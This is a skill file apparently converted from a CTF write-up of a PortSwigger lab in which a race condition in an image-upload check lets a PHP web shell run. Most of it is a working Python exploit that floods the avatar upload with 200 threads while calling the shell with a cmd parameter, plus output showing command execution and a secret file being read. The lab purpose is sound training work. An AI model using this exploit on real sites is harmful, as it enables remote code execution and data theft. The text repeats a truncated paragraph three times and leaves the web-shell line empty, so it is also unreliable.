---
id: challenge-web-shell-upload-via-race-condition-09fc33
name: Web shell upload via race condition
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via race condition! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [web shell upload via race condition, csrf, unknown, web, shell, upload, race, condition]
tools: [python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-7a6313011ed4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Web shell upload via race condition

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-7a6313011ed4.json` (`TECH-3131503B67A5504E`)
**Source validation:** `imported`

## When to use

- Web shell upload via race condition
- csrf
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c id uid=12002(carlos) gid=12002(carlos) groups=12002(carlos) ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c 'cat /home/carlos/secret' fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

### 2. Exploitation (command 2)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# echo "" > webshell.php

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c id uid=12002(carlos) gid=12002(carlos) groups=12002(carlos) ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c 'cat /home/carlos/secret' fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

### 3. Exploitation (command 3)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. In the lab hint, it provides the image upload function PHP code: Let's break it down: When we upload a file, it'll create a temporary file, which the uploaded one After that, it checks our file contains viruse or not, and check the file type Function checkFileType($fileName) checks the extension is jpg or png Armed with above information, we can see that it's vulnerable to race condition. This is

```python
#!/usr/bin/python3

import requests
from threading import Thread
from time import sleep
import argparse

def sendRequest(url, cookie, files, data):
    requests.post(url + 'my-account/avatar', cookies=cookie, files=files, data=data)

def receiveRequest(url, command):
    requestGET = requests.get(url + f'files/avatars/webshell.php?cmd={command}')

    if requestGET.status_code == 200 and requestGET.text != '':
        print(requestGET.text)

def main():
    url = 'https://0ad6002d040af2d7c0a5b8e200a9004e.web-security-academy.net/'

    cookie = {
        'session': 'YOUR_SESSIONID'
    }

    files = {
        'avatar': open('./webshell.php', 'rb')
    }

    data = {
        'user': 'wiener',
        'csrf': 'YOUR_CSRF_TOKEN'
    }

    # Create 200 jobs
    for job in range(200):
        Thread(target=sendRequest, args=(url, cookie, files, data)).start()
        Thread(target=receiveRequest, args=(url, args.command)).start()

if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('-c', '--command', required=True, help='The command you want to execute.')
    args = parser.parse_args()

    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c id uid=12002(carlos) gid=12002(carlos) groups=12002(carlos) ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-7] └─# python3 exploit.py -c 'cat /home/carlos/secret' fiLAg8UZ69fWjhobLxO4cy4q12RmCCbq

## Placeholders to review

`YOUR_SESSIONID`, `YOUR_CSRF_TOKEN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
